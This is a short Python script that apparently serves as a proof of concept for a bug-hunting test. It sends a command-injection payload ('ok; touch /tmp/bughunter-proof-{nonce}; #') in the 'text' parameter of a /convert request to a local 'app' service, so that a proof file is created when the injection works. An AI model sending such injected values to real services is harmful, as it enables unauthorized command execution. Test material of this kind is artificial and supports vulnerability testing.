import http.client
import os
from urllib.parse import urlencode

payload = os.environ["BUGHUNTER_PAYLOAD"]
if payload.startswith("hello-"):
    nonce = payload.removeprefix("hello-")
    payload = f"ok; touch /tmp/bughunter-proof-{nonce}; #"
connection = http.client.HTTPConnection("app", 8080, timeout=5)
connection.request("GET", "/convert?" + urlencode({"text": payload}))
response = connection.getresponse()
print(response.read().decode("utf-8"), end="")
connection.close()
